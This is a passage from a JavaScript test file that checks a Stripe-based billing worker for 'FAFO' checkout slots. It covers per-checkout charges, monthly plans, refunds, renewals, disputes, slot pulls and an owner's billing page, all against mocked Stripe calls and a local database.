    const re = sx.refunds.at(-1);
    assert.deepEqual([re.amount, re.payment_intent, re.metadata.fafo_pay], [1000, s.payment_intent, p.body.pay]);
    assert.equal(lastStripe("POST", "/v1/refunds").idem, `refund:${p.body.pay}`);
    assert.deepEqual(posts(before), ["💳 **Tess** paid $20 for 1 checkout · refunded $10 for 1 canceled, waived or already paid"]);
    assert.equal(await hook("checkout.session.completed", s), 200);
    assert.equal(sx.refunds.filter((x) => x.payment_intent === s.payment_intent).length, 1, "refunded once");
  });
  await test("an expired session leaves its checkouts owed", async () => {
    await alerts([billEv({ orderNo: "TB-4001" })]);
    const p = await checkout(tessKey, { kind: "pay" }), s = sessionOf(p.body.url);
    Object.assign(s, { status: "expired", url: null });
    assert.equal(await hook("checkout.session.expired", s), 200);
    const st = await billOf(tessKey);
    assert.deepEqual([st.payments.find((x) => x.id === p.body.pay).status, st.lines.find((l) => l.orderNo === "TB-4001").state, st.owed], ["expired", "due", 1000]);
  });
  let sub1;
  await test("the monthly plan needs how many slots are on, and no more than it covers (409)", async () => {
    assert.equal((await checkout(tessKey, { kind: "monthly", extras: 0 })).status, 400);
    const r = await checkout(tessKey, { kind: "monthly", extras: 0, on: 12 });
    assert.deepEqual([r.status, r.body.on, r.body.slots], [409, 12, 10]); assert.match(r.body.error, /Switch 2 off/);
    assert.deepEqual((await checkout(tessKey, { kind: "monthly", extras: 1, on: 26 })).body.slots, 25);
    assert.equal((await checkout(tessKey, { kind: "monthly", extras: 2, on: 2 })).status, 400, "one extra 15 at most");
  });
  await test("subscribing: Stripe's prices are made once, the plan starts once Stripe says so, and the limit is the plan's 10", async () => {
    const before = webhookPosts.length;
    const m = await checkout(tessKey, { kind: "monthly", extras: 0, on: 3 });
    assert.equal(m.status, 200, JSON.stringify(m.body)); assert.deepEqual(Object.keys(m.body).sort(), ["pay", "url"]);
    const lookup = lastStripe("GET", "/v1/prices");
    assert.deepEqual(lookup.params, { "lookup_keys[0]": "fafo_monthly_base", "lookup_keys[1]": "fafo_monthly_extra", limit: "10" });
    assert.deepEqual(stripeCalls.filter((c) => c.path === "/v1/products").map((c) => c.params), [{ id: "fafo_monthly", name: "FAFO monthly plan (10 slots)" }, { id: "fafo_extra_slots", name: "FAFO extra 15 slots" }]);
    const made = stripeCalls.filter((c) => c.method === "POST" && c.path === "/v1/prices").map((c) => c.params);
    assert.deepEqual(made, [{ product: "fafo_monthly", unit_amount: "2500", currency: "usd", "recurring[interval]": "month", lookup_key: "fafo_monthly_base" },
      { product: "fafo_extra_slots", unit_amount: "2500", currency: "usd", "recurring[interval]": "month", lookup_key: "fafo_monthly_extra" }]);
    const base = [...sx.prices.values()].find((x) => x.lookup_key === "fafo_monthly_base").id;
    const c = lastStripe("POST", "/v1/checkout/sessions");
    assert.deepEqual({ ...c.params, expires_at: 0 }, { mode: "subscription", customer: tessCus, "line_items[0][price]": base, "line_items[0][quantity]": "1",
      "subscription_data[metadata][fafo_license]": tessHash, "allowed_payment_method_types[0]": "card", "allowed_payment_method_types[1]": "link", client_reference_id: m.body.pay,
      "metadata[fafo_license]": tessHash, "metadata[fafo_pay]": m.body.pay, success_url: `${BASE}/billing/done?s={CHECKOUT_SESSION_ID}`, cancel_url: `${BASE}/billing/done?c=1`, expires_at: 0 });
    assert.equal((await billOf(tessKey)).plan, "checkout", "nothing until Stripe says so");
    sub1 = sxSubscribe(sessionOf(m.body.url).id);
    assert.equal(await hook("checkout.session.completed", sessionOf(m.body.url)), 200);
    const st = await billOf(tessKey);
    assert.equal(st.plan, "monthly");
    assert.deepEqual({ ...st.sub, periodEnd: 0 }, { status: "active", cancelAtEnd: false, extras: 0, paused: false, periodEnd: 0, slots: 10 });
    assert.equal(st.sub.periodEnd, sub1.items.data[0].current_period_end * 1000);
    assert.equal(st.payments.find((x) => x.id === m.body.pay).status, "paid");
    assert.deepEqual(posts(before), ["🗓️ **Tess** started the monthly plan (10 slots)"]);
    assert.deepEqual(await (await api("/slots/limit", tessKey)).json(), { limit: 10, request: null, canRequest: false, plan: "monthly", discord: "tess" });
    const req = await api("/slots/request", tessKey, { requested: 30 });
    assert.equal(req.status, 409); assert.deepEqual(await req.json(), { error: "Add 15 slots in Invoice" });
    assert.equal(await hook("customer.subscription.created", sub1), 200);
    assert.equal(webhookPosts.length, before + 1, "told once");
  });
  await test("on the monthly plan: more slots on than it has are refused (402); checkouts it covers aren't billed", async () => {
    const own = [ownFile([["Tess Own", "tess.own@example.com"]]), loginsFile(["tess.own@example.com"])];
    const r = await submit(tessKey, own, { on: 11 });
    assert.equal(r.status, 402);
    assert.deepEqual(await r.json(), { error: "Your plan has 10 slots. Switch 1 off first.", billing: { reason: "over-limit", slots: 10, on: 11 } });
    const many = await submit(tessKey, [ownFile(Array.from({ length: 11 }, (_, i) => [`Tess M${i}`, `tess.m${i}@example.com`]))], { on: 2 });
    assert.equal(many.status, 402, "a batch bigger than the plan");
    assert.equal((await submit(tessKey, own, { on: 2, name: "Tess" })).status, 200);
    const n = (await billOf(tessKey)).lines.length;
    await alerts([billEv({ orderNo: "TB-5001" })]);
    assert.equal((await billOf(tessKey)).lines.length, n, "covered by the plan");
  });
  await test("the extra 15 slots: added (charged now), refused while too many are on, removed; a declined card says so", async () => {
    const before = webhookPosts.length;
    const add = await checkout(tessKey, { kind: "extras", extras: 1, on: 12 });
    assert.equal(add.status, 200, JSON.stringify(add.body));
    const extra = [...sx.prices.values()].find((x) => x.lookup_key === "fafo_monthly_extra").id;
    assert.deepEqual(lastStripe("POST", `/v1/subscriptions/${sub1.id}`).params, { "items[0][price]": extra, "items[0][quantity]": "1", proration_behavior: "always_invoice", payment_behavior: "pending_if_incomplete" });
    assert.deepEqual([add.body.sub.extras, add.body.sub.slots], [1, 25]);
    assert.equal((await (await api("/slots/limit", tessKey)).json()).limit, 25);
    assert.deepEqual(posts(before), ["🗓️ **Tess**'s monthly plan is now 25 slots"]);
    const no = await checkout(tessKey, { kind: "extras", extras: 0, on: 12 });
    assert.deepEqual([no.status, no.body.slots], [409, 10]);
    const rm = await checkout(tessKey, { kind: "extras", extras: 0, on: 5 });
    assert.equal(rm.status, 200);
    const item = lastStripe("POST", `/v1/subscriptions/${sub1.id}`).params;
    assert.deepEqual(Object.keys(item).sort(), ["items[0][deleted]", "items[0][id]", "proration_behavior"]); assert.equal(item.proration_behavior, "create_prorations");
    assert.equal(rm.body.sub.slots, 10);
    sx.declineNext = true;
    const d = await checkout(tessKey, { kind: "extras", extras: 1, on: 5 });
    assert.deepEqual([d.status, d.body], [402, { error: "Your card was declined." }]);
    assert.equal((await billOf(tessKey)).sub.slots, 10);
    sx.pendingNext = true;
    const p = await checkout(tessKey, { kind: "extras", extras: 1, on: 5 });
    assert.equal(p.status, 200); assert.match(p.body.url, /^https:\/\/invoice\.stripe\.test\/i\//, "a card that needs the buyer: its invoice's page");
    assert.equal((await billOf(tessKey)).sub.slots, 10, "not until it's paid");
  });
  await test("a renewal covers its month only once it's paid; one that fails turns Submit off (402); checkouts meanwhile wait, and are covered once it's paid", async () => {
    const before = webhookPosts.length, paidThrough = Date.now() - 2 * 86400000;
    // The first month was paid through two days ago (it began 32 days ago), and Stripe has just renewed the plan: the
    // subscription is still active, and the new month's invoice is a draft until it's charged, about an hour later.
    sqlRun(`UPDATE billing_subs SET paid_through = ${paidThrough}, period_end = ${paidThrough}, started_at = ${Date.now() - 32 * 86400000} WHERE sub_id = '${sub1.id}'`);
    for (const i of sx.invoices.values()) if (i.subscription === sub1.id && i.status === "open") i.status = "void";   // the extra slots' unpaid one
    const renewal = sxRenew(sub1, 28);
    const subRow = () => dbRows(`SELECT paid_through, period_end, invoice_status FROM billing_subs WHERE sub_id = '${sub1.id}'`)[0];
    const st0 = await billOf(tessKey);   // its period has ended: asked again (the lazy check)
    assert.deepEqual([subRow().paid_through, subRow().period_end, subRow().invoice_status, st0.block], [paidThrough, sub1.items.data[0].current_period_end * 1000, "draft", null]);
    assert.equal(await hook("customer.subscription.updated", sub1), 200);
    assert.equal(subRow().paid_through, paidThrough, "not paid for yet, by the webhook either");
    await alerts([billEv({ orderNo: "TB-6001" })]);
    assert.equal((await lineOf(tessKey, "TB-6001")).state, "held", "a checkout while it's being paid waits for it");
    // The charge fails.
    sub1.status = "past_due"; renewal.status = "open";
    assert.equal(await hook("invoice.payment_failed", { id: renewal.id, object: "invoice", parent: { type: "subscription_details", subscription_details: { subscription: sub1.id } } }), 200);
    assert.equal(subRow().paid_through, paidThrough);
    const st = await billOf(tessKey);
    assert.deepEqual([st.sub.status, st.block], ["past_due", { reason: "past-due", text: "Your monthly payment didn't go through." }]);
    assert.deepEqual(posts(before), ["⚠️ **Tess**'s monthly payment failed · about 2 slots out"]);
    const r = await submit(tessKey, [ownFile([["Tess Own", "tess.own@example.com"]])], { on: 2 });
    assert.equal(r.status, 402); assert.equal((await r.json()).billing.reason, "past-due");
    const owed = st.owed;
    await alerts([billEv({ orderNo: "TB-6002" })]);
    const held = await billOf(tessKey);
    assert.deepEqual([held.lines.find((l) => l.orderNo === "TB-6002").state, held.owed], ["held", owed], "on hold, not owed");
    const now = await checkout(tessKey, { kind: "invoice" });
    assert.deepEqual(now.body, { url: renewal.hosted_invoice_url });
    // Paid on Stripe's page; without its webhook, the next check a minute later sees it.
    renewal.status = "paid"; sub1.status = "active";
    sqlRun(`UPDATE billing_subs SET synced_at = synced_at - 61000 WHERE sub_id = '${sub1.id}'`);
    const ok = await billOf(tessKey);
    assert.deepEqual([ok.lines.find((l) => l.orderNo === "TB-6001").state, ok.lines.find((l) => l.orderNo === "TB-6002").state, ok.block, ok.sub.status], ["canceled", "canceled", null, "active"]);
    assert.deepEqual(dbRows("SELECT cancel_src FROM billing_lines WHERE order_no IN ('TB-6001', 'TB-6002')").map((x) => x.cancel_src), ["covered", "covered"]);
    assert.equal(subRow().paid_through, sub1.items.data[0].current_period_end * 1000, "paid through the new month");
    assert.equal(await hook("invoice.paid", { id: renewal.id, object: "invoice", parent: { type: "subscription_details", subscription_details: { subscription: sub1.id } } }), 200);
    assert.equal((await lineOf(tessKey, "TB-6001")).state, "canceled");
  });
  await test("ending the plan: set to end (and back), then pay per checkout once it ends", async () => {
    const before = webhookPosts.length;
    const c1 = await checkout(tessKey, { kind: "cancel", then: "checkout" });
    assert.deepEqual([c1.status, c1.body.nextPlan, c1.body.sub.cancelAtEnd], [200, "checkout", true]);
    assert.equal(lastStripe("POST", `/v1/subscriptions/${sub1.id}`).params.cancel_at_period_end, "true");
    const back = await checkout(tessKey, { kind: "resume" });
    assert.deepEqual([back.body.nextPlan, back.body.sub.cancelAtEnd], [null, false]);
    await checkout(tessKey, { kind: "cancel", then: "checkout" });
    assert.ok(posts(before).every((m) => m.startsWith("🗓️ **Tess**'s monthly plan will end <t:")), JSON.stringify(posts(before)));
    // Two checkouts waiting on its payment when it ends: owed then, due by the end of the Sunday after the day it ended, or
    // later if one was due later already (never earlier).
    const late = dueLater(), held = (no, due) => `('h${rid().slice(0, 10)}', '${tessHash}', 'live', 'target', '${no}', '${today}', 'alert', 500, ${Date.now()}, ${due}, '${sub1.id}')`;
    sqlRun(`INSERT INTO billing_lines (id, key_hash, mode, store, order_no, order_at, source, amount, created_at, due_at, held_sub) VALUES ${held("TB-HELD-1", Date.now() - 2 * DAY)}, ${held("TB-HELD-2", late)}`);
    Object.assign(sub1, { status: "canceled", ended_at: sxNow() });
    const n = webhookPosts.length, t0 = Date.now();
    assert.equal(await hook("customer.subscription.deleted", sub1), 200);
    const t1 = Date.now(), released = dbRows("SELECT order_no, held_sub, due_at FROM billing_lines WHERE order_no LIKE 'TB-HELD-%' ORDER BY order_no");
    assert.deepEqual(released.map((x) => [x.order_no, x.held_sub]), [["TB-HELD-1", null], ["TB-HELD-2", null]]);
    assert.ok(dueNowIn(t0, t1, released[0].due_at), `${released[0].due_at}: the Sunday after the day the plan ended`);
    assert.equal(released[1].due_at, late, "one due later keeps its date");
    sqlRun("DELETE FROM billing_lines WHERE order_no LIKE 'TB-HELD-%'");
    const st = await billOf(tessKey);
    assert.deepEqual([st.plan, st.nextPlan, st.sub, st.block], ["checkout", null, null, null]);
    assert.deepEqual(posts(n), ["🗓️ **Tess**'s monthly plan ended · pay per checkout · about 2 slots out"]);
    assert.deepEqual(await (await api("/slots/limit", tessKey)).json().then((x) => [x.limit, x.stores, x.canRequest]), [20, { target: 20, pokemoncenter: 20, costco: 20 }, true], "back to the limits they had");
  });
  let sub2;
  await test("a second monthly plan made alongside the first is canceled at once, and the channel hears", async () => {
    const m = await checkout(tessKey, { kind: "monthly", extras: 0, on: 2 });
    sub2 = sxSubscribe(sessionOf(m.body.url).id);
    assert.equal(await hook("checkout.session.completed", sessionOf(m.body.url)), 200);
    assert.equal((await billOf(tessKey)).plan, "monthly");
    const dup = await checkout(tessKey, { kind: "monthly", extras: 0, on: 2 });
    assert.deepEqual([dup.status, dup.body.error, dup.body.plan], [409, "You already have a monthly plan.", "monthly"]);
    const before = webhookPosts.length;
    const sub3 = sxSub(tessCus, [[...sx.prices.values()].find((x) => x.lookup_key === "fafo_monthly_base").id], { fafo_license: tessHash });
    assert.equal(await hook("customer.subscription.created", sub3), 200);
    assert.equal(sub3.status, "canceled");
    assert.equal(lastStripe("DELETE", `/v1/subscriptions/${sub3.id}`).idem, `dupcancel:${sub3.id}`);
    assert.deepEqual(posts(before), ["⚠️ **Tess** paid for a second monthly plan; it was canceled. Refund its first payment in Stripe."]);
    assert.equal(await hook("customer.subscription.deleted", sub3), 200);
    assert.equal(webhookPosts.length, before + 1, "told once");
    const st = await billOf(tessKey);
    assert.deepEqual([st.plan, st.sub.status], ["monthly", "active"], "the first one stays");
  });
  await test("switching to pay per checkout ends a paid-up monthly plan at its period's end", async () => {
    const r = await (await api("/billing/plan", tessKey, { plan: "checkout" })).json();
    assert.deepEqual([r.plan, r.nextPlan, r.sub.cancelAtEnd], ["monthly", "checkout", true]);
    assert.match(r.message, /^Your monthly plan ends \d{4}-\d\d-\d\d; after that you pay per checkout\.$/);
    await checkout(tessKey, { kind: "resume" });
  });
  let umaBatch1;
  await test("their own accounts: a checkout their FAFO reports is billed only while that account was out as a slot", async () => {
    umaKey = await newBuyer("uma"); umaHash = hashOf(umaKey);
    await api("/billing/plan", umaKey, { plan: "checkout" });
    umaBatch1 = "ub" + rid();
    assert.equal((await submit(umaKey, [ownFile([["Uma One", "uma.one@example.com"], ["Uma Both", "both.own@example.com"]]), loginsFile(["uma.one@example.com", "both.own@example.com"])], { name: "Uma", on: 2, batch: umaBatch1 })).status, 200);
    const order = (o) => ({ account: "Uma.One@example.com", store: "target", orderNo: "uo-1", at: today, stage: "placed", item: "Sample ETB", qty: "1", ...o });
    const report = async (orders) => (await api("/billing/checkouts", umaKey, { orders })).json();
    const old = new Date(Date.now() - 3 * 86400000).toISOString().slice(0, 10);
    assert.deepEqual(await report([order(), order({ account: "never.sent@example.com", orderNo: "UO-X1" }), order({ store: "pokemoncenter", orderNo: "UO-X2" }), order({ at: old, orderNo: "UO-X3" }), order({ stage: "shipped", orderNo: "UO-X4" })]),
      { ok: true, added: 1, canceled: 0, ignored: 4 });
    assert.deepEqual(await report([order()]), { ok: true, added: 0, canceled: 0, ignored: 1 }, "the same report again adds nothing");
    assert.deepEqual(await report([order({ orderNo: "UO-2", stage: "canceled" }), order({ orderNo: "UO-2" })]), { ok: true, added: 1, canceled: 1, ignored: 0 }, "placed first, then canceled");
    sqlRun(`INSERT INTO alert_accounts (key_hash, store, order_no, account, updated_at) VALUES ('${umaHash}', 'target', 'UO-S1', 'acct.s@example.com', ${Date.now()})`);
    assert.deepEqual(await report([order({ orderNo: "uo-s1" })]), { ok: true, added: 0, canceled: 0, ignored: 1 }, "an order the owner sent them (a FAFO before 1.9.139 took its forwarded email for its own): never billed");
    const st = await billOf(umaKey);
    const l = st.lines.find((x) => x.orderNo === "UO-1");
    assert.deepEqual([l.source, l.state, l.acctHash, l.disputable, l.item, st.lines.find((x) => x.orderNo === "UO-2").state], ["buyer", "due", acctOf("uma.one@example.com"), true, "Sample ETB", "canceled"]);
    assert.deepEqual(st.report.accts.slice().sort(), [acctOf("both.own@example.com"), acctOf("uma.one@example.com")].sort());
    assert.ok(st.report.from <= today, "from when they first went out");
    assert.equal((await api("/billing/checkouts", umaKey, { orders: [] })).status, 400);
    assert.equal((await api("/billing/checkouts", umaKey, { orders: Array.from({ length: 201 }, () => order()) })).status, 400);
  });
  await test("disputing a checkout their FAFO reported: owed, never overdue, until the owner answers; the channel gets a link", async () => {
    const l = await lineOf(umaKey, "UO-1"), before = webhookPosts.length;
    const r = await api("/billing/dispute", umaKey, { id: l.id, note: "Not a slot I sent\nfrom FAFO" });
    assert.equal(r.status, 200);
    const st = await r.json();
    assert.deepEqual([st.lines.find((x) => x.orderNo === "UO-1").state, st.owed], ["disputed", 1000]);
    const m = posts(before);
    assert.equal(m.length, 1);
    assert.match(m[0], new RegExp(`^❓ \\*\\*Uma\\*\\* says Target #UO-1 \\(${today}\\) wasn't your checkout: "Not a slot I sent from FAFO" · \\[Answer\\]\\(${BASE}/billing/list/[A-Za-z0-9_-]+\\?t=[A-Za-z0-9_-]+&b=${umaHash.slice(0, 16)}\\)$`));
    assert.equal((await api("/billing/dispute", umaKey, { id: l.id, note: "again" })).status, 409, "once");
    assert.equal((await api("/billing/dispute", tessKey, { id: (await lineOf(tessKey, "TB-4001")).id })).status, 409, "only a line their FAFO reported");
    sqlRun(`UPDATE billing_lines SET due_at = ${pastDue()} WHERE order_no = 'UO-1'`);
    const late = await billOf(umaKey);
    assert.deepEqual([late.lines.find((x) => x.orderNo === "UO-1").state, late.overdue, late.block], ["disputed", 0, null]);
  });
  await test("a pulled slot's own account stops being billed after the pull (once the owner is told); a declined batch's never is", async () => {
    const slots = [{ store: "Target", profile: "Uma One", email: "uma.one@example.com", card: "Visa 4242" }];
    // A pull the owner never hears of (for a key nothing was sent to, or one that couldn't be posted) closes nothing.
    const unsent = await api("/pull", umaKey, { keyId: "0000-0000", name: "Uma", batch: "up" + rid(), slots });
    assert.deepEqual(await unsent.json(), { ok: true, forwarded: false });
    webhookFail.push(500);
    assert.equal((await api("/pull", umaKey, { keyId: "CSV", name: "Uma", batch: "up" + rid(), slots })).status, 502);
    assert.equal(windowsOf(umaBatch1).find((x) => x.profile === "Uma One").pulled_at, null, "still out");
    const pull = await api("/pull", umaKey, { keyId: "CSV", name: "Uma", batch: "up" + rid(), slots });
    assert.equal(pull.status, 200);
    assert.ok(windowsOf(umaBatch1).find((x) => x.profile === "Uma One").pulled_at > 0, "closed by the slot's store and profile");
    const later = new Date(Date.now() + 2 * 86400000).toISOString().slice(0, 10);
    const report = async (o) => (await api("/billing/checkouts", umaKey, { orders: [{ account: "uma.one@example.com", store: "target", orderNo: "UO-3", at: today, stage: "placed", ...o }] })).json();
    assert.equal((await report({ at: later, orderNo: "UO-LATE" })).added, 0, "after the pull");
    assert.equal((await report({})).added, 1, "the day of the pull");
    const before = webhookPosts.length, batch = "ud" + rid();
    assert.equal((await submit(umaKey, [ownFile([["Uma Two", "uma.two@example.com"]]), loginsFile(["uma.two@example.com"])], { name: "Uma", on: 3, batch })).status, 200);
    assert.equal(windowsOf(batch).length, 1);
    assert.equal((await report({ account: "uma.two@example.com", orderNo: "UO-W" })).added, 1, "reported while the batch waited");
    const link = approveLink(webhookPosts.slice(before).find((x) => x.content.startsWith("📦")).content);
    await (await fetchOnce(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action: "decline" }) })).text();
    assert.deepEqual(windowsOf(batch), [], "declined: as if it never went out");
    assert.equal((await lineOf(umaKey, "UO-W")).state, "canceled", "and what was reported on it meanwhile comes off");
    assert.deepEqual(dbRows("SELECT cancel_src FROM billing_lines WHERE order_no = 'UO-W'"), [{ cancel_src: "declined" }]);
    assert.equal((await report({ account: "uma.two@example.com", orderNo: "UO-4" })).added, 0);
    assert.ok(!(await billOf(umaKey)).report.accts.includes(acctOf("uma.two@example.com")));
  });
  let umaAcct, umaPay;
  await test("an assigned account's slot pulled: orders on it after the pull aren't billed, though the alert still goes", async () => {
    const batch = "ua" + rid();
    assert.equal((await submit(umaKey, [ownFile([["Uma Given", ""]], 1)], { name: "Uma", on: 3, batch })).status, 200);
    umaAcct = dbRows(`SELECT email FROM accounts WHERE key_hash = '${umaHash}' AND store = 'target' AND profile = 'Uma Given'`)[0].email;
    assert.equal((await api("/pull", umaKey, { keyId: "CSV", name: "Uma", batch: "up" + rid(), slots: [{ store: "Target", profile: "Uma Given", email: "Assigned account", storeKey: "target" }] })).status, 200);
    assert.deepEqual(dbRows(`SELECT store, profile, batch FROM billing_pulled WHERE key_hash = '${umaHash}'`), [{ store: "target", profile: "Uma Given", batch }]);
    const later = new Date(Date.now() + 2 * 86400000).toISOString().slice(0, 10);
    assert.equal((await alerts([billEv({ account: umaAcct, orderNo: "UG-LATE", at: later })])).sent, 1);
    assert.equal(await lineOf(umaKey, "UG-LATE"), undefined);
    await alerts([billEv({ account: umaAcct, orderNo: "UG-1" })]);
    assert.equal((await lineOf(umaKey, "UG-1")).source, "alert", "the day of the pull still counts");
    // Uma pays what's owed (not the disputed one). One was written when a checkout cost $5 (from 2026-11-12, when the owner
    // made it $5, to 2026-11-13, when they made it $10 again): it keeps that amount, and each is paid at its own, one Stripe
    // line per amount.
    assert.equal((await lineOf(umaKey, "UO-3")).amount, 1000, "today's price");
    sqlRun("UPDATE billing_lines SET amount = 500 WHERE order_no = 'UG-1'");
    const p = await checkout(umaKey, { kind: "pay" });
    assert.deepEqual([p.body.n, p.body.amount], [2, 1500], "UO-3 and UG-1; the disputed one waits");
    const items = lastStripe("POST", "/v1/checkout/sessions").params;
    assert.deepEqual([items["line_items[0][price_data][unit_amount]"], items["line_items[0][quantity]"], items["line_items[0][price_data][product_data][description]"],
      items["line_items[1][price_data][unit_amount]"], items["line_items[1][quantity]"], items["line_items[1][price_data][product_data][description]"]],
      ["1000", "1", "1 checkout: Target #UO-3", "500", "1", "1 checkout: Target #UG-1"]);
    const s = sxPay(sessionOf(p.body.url).id);
    assert.equal(s.amount_total, 1500);
    const before = webhookPosts.length;
    assert.equal(await hook("checkout.session.completed", s), 200);
    const st = await billOf(umaKey);
    assert.deepEqual([st.lines.find((l) => l.orderNo === "UO-3").state, st.lines.find((l) => l.orderNo === "UG-1").state, st.payments.find((x) => x.id === p.body.pay).refund], ["paid", "paid", 0]);
    assert.deepEqual(posts(before), ["💳 **Uma** paid $15 for 2 checkouts"]);
    umaPay = { ...p.body, pi: s.payment_intent };
  });
  await test("a Stripe customer deleted in the Dashboard is made again, with a new idempotency key (or Stripe would answer with the one that's gone)", async () => {
    const old = dbRows(`SELECT customer_id FROM billing WHERE key_hash = '${umaHash}' AND mode = 'live'`)[0].customer_id;
    sx.customers.delete(old);
    const m = await checkout(umaKey, { kind: "monthly", extras: 0, on: 3 });
    assert.equal(m.status, 200, JSON.stringify(m.body));
    const cus = lastStripe("POST", "/v1/customers");
    assert.equal(cus.idem, `cus:live:${umaHash}:1`);
    const now = dbRows(`SELECT customer_id FROM billing WHERE key_hash = '${umaHash}' AND mode = 'live'`)[0].customer_id;
    assert.ok(now !== old && sx.customers.has(now) && sessionOf(m.body.url).customer === now);
    Object.assign(sessionOf(m.body.url), { status: "expired", url: null });
    assert.equal(await hook("checkout.session.expired", sessionOf(m.body.url)), 200);
  });
  await test("a card payment disputed with the bank turns Submit off until the owner clears it; refunds made in Stripe are told", async () => {
    const before = webhookPosts.length;
    const dispute = { id: "dp_sample1", object: "dispute", charge: "ch_sample1", payment_intent: umaPay.pi, amount: 1500, status: "needs_response" };
    assert.equal(await hook("charge.dispute.created", dispute), 200);
    const st = await billOf(umaKey);
    assert.deepEqual(st.block, { reason: "disputed-payment", text: "A payment is disputed with your bank. Contact your seller." });
    assert.equal((await submit(umaKey, [ownFile([["Uma One", "uma.one@example.com"]])], { on: 3, name: "Uma" })).status, 402);
    assert.equal(await hook("charge.dispute.created", dispute), 200);
    assert.equal(await hook("charge.dispute.closed", { ...dispute, status: "won" }), 200);
    const m = posts(before);
    assert.equal(m.length, 3, JSON.stringify(m));
    assert.equal(m[0], "⚠️ **Uma** disputed $15 with their bank. Submit is off for them until you clear it on the Billing page.");
    assert.equal(m[1], "⛔ **Uma** tried to send 1 slot: a payment is disputed with their bank", "the refused batch");
    assert.match(m[2], /^⚖️ \*\*Uma\*\*'s dispute of \$15 was closed \(won\)\./, "and the dispute told once");
    const n = webhookPosts.length;
    sx.refunds.push({ id: "re_dashboard1", object: "refund", amount: 500, payment_intent: umaPay.pi, metadata: {}, status: "succeeded", created: sxNow() });
    assert.equal(await hook("charge.refunded", { id: "ch_sample1", object: "charge", payment_intent: umaPay.pi, customer: null, amount_refunded: 500 }), 200);
    assert.deepEqual(posts(n), ["↩️ Refunded $5 to **Uma**"]);
    const tessRefund = sx.refunds.find((x) => x.metadata.fafo_pay && x.amount === 1000 && x.payment_intent !== umaPay.pi);
    assert.equal(await hook("charge.refunded", { id: "ch_sample2", object: "charge", payment_intent: tessRefund.payment_intent, customer: tessCus, amount_refunded: 1000 }), 200);
    assert.equal(webhookPosts.length, n + 1, "not the worker's own refund");
  });
  let billLink;
  await test("the Billing page: only the owner's own FAFO asks for it; its link goes to the channel for 24 hours", async () => {
    const no = await api("/billing/list", tessKey, { name: "Tess" });
    assert.equal(no.status, 403); assert.deepEqual(await no.json(), { error: "Only your own FAFO can open billing" });
    assert.equal((await api("/billing/list", null, {})).status, 401);
    const before = webhookPosts.length;
    const r = await api("/billing/list", bobKey, { name: "Owner" });
    assert.deepEqual([r.status, await r.json()], [200, { status: "sent" }]);
    const m = posts(before)[0];
    assert.match(m, /^💳 \*\*Billing\*\*\n\[See billing\]\(http[^)]+\/billing\/list\/[A-Za-z0-9_-]+\?t=[A-Za-z0-9_-]+\) · the link works for 24 hours$/);
    billLink = m.match(/\((http[^)]+)\)/)[1];
    const p = await fetchOnce(billLink), html = unescape(await p.text());
    assert.equal(p.status, 200); assert.equal(p.headers.get("cache-control"), "no-store");
    assert.ok(html.includes("Payments are on") && /Owed \$\d+ · Overdue \$\d+ · Paid in the last 30 days \$\d+ · \d+ monthly plans? · \d+ Friends and Family/.test(html), html.slice(0, 2000));
    assert.ok(/Order alerts: last from your FAFO (just now|\d+ min ago)\./.test(html), "the owner's FAFO sends order alerts");
    assert.ok(/<td class="em">@tess · Tess<br>/.test(html) && /<td class="em">@uma · Uma<br>/.test(html), "the buyers");
    assert.ok(/@gina[^<]*<br><span[^>]*>License …\w{4}<\/span><\/td>\s*<td>Friends and Family · \$5 per checkout<\/td>\s*<td class="st">(Paid up|Older FAFO)<\/td>/.test(html), "approved before: Friends and Family, at their price, and charged like anyone");
    assert.ok(/@bob[^<]*<br><span[^>]*>License …\w{4}<\/span><\/td>\s*<td>Your FAFO<\/td>\s*<td class="st">Not charged<\/td>/.test(html));
    assert.ok(/@vic[^<]*<br><span[^>]*>License …\w{4}<\/span><\/td>\s*<td>Friends and Family · \$5 per checkout<\/td>\s*<td class="st"[^>]*>\$5 owed<\/td>/.test(html), "what they owe counts");
    assert.ok(/<td>Monthly · 10 slots · renews \d{4}-\d\d-\d\d<\/td>/.test(html), "Tess's plan");
    assert.ok(html.includes(`<p class="small">A checkout is ${TIER_WORDS}, due by the end of the Sunday after it (Eastern time; free if the store cancels it first), or $25 a month for 10 slots ($50 for 25). Friends and Family pay $5 per checkout, due the same way. When FAFO can't tell an order's amount, it's $10. Buyers you approved before payments began are Friends and Family; Details moves anyone either way.`),
      "the prices by the order's amount, the monthly plan's while it's offered, Friends and Family's, and the price when the amount isn't known");
    assert.ok(!html.includes("never charged"));
    assert.ok(BOX_RE("10\\.00").test(html), "the box for the price when the amount isn't known");
    assert.ok(!/price-family|Friends and Family price/.test(html), "no box for Friends and Family's: they always pay $5");
    assert.ok(html.includes("sessionStorage.setItem(KEY, f.value)"), "the search is kept for the tab");
    for (const k of [tessKey, umaKey, ginaKey, bobKey]) assert.ok(!html.includes(k), "never a whole key");
    assert.equal((await fetchOnce(billLink.replace(/t=[^&]+/, "t=wrong"))).status, 404);
    assert.equal((await fetchOnce(billLink.replace(/\/billing\/list\/[^?]+/, "/billing/list/nope1234"))).status, 404);
    assert.equal((await fetchOnce(billLink, { method: "PUT" })).status, 405);
  });
  // A 500 here is the local database still held by the test's own `wrangler d1 execute` a moment before (never a thing
  // in Cloudflare): tried once more a second later.
  const billPost = async (link, body, tries = 2) => { const r = await fetchOnce(link.split("?")[0], { method: "POST", redirect: "manual", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), ...body }) });
    const text = await r.text();
    if (r.status === 500 && tries > 1) { await new Promise((ok) => setTimeout(ok, 1000)); return billPost(link, body, tries - 1); }
    return { status: r.status, location: r.headers.get("location") || "", text: unescape(text) }; };
  const doneOf = (loc) => new URL(loc, BASE).searchParams.get("done"), errOf = (loc) => new URL(loc, BASE).searchParams.get("err");
  await test("Billing page: Friends and Family pauses a live monthly plan on Stripe, Charge resumes it; Stripe saying no changes nothing", async () => {
    const b = tessHash.slice(0, 16);
    const view = unescape(await (await fetchOnce(`${billLink}&b=${b}`)).text());
    assert.ok(view.includes("Their invoice") && view.includes("Target #TB-4001") && view.includes('value="family">Friends and Family<'), view.slice(0, 1500));
    assert.ok(new RegExp(`Target #TB-4001[\\s\\S]*?<span style="font-size:12px;white-space:nowrap">due ${DUE.dueText((await lineOf(tessKey, "TB-4001")).dueAt)}</span>`).test(view) && /due Sun, [A-Z][a-z]{2} \d{1,2}</.test(view),
      "a due date says its Sunday, as in Eastern time (in UTC it's Monday)");
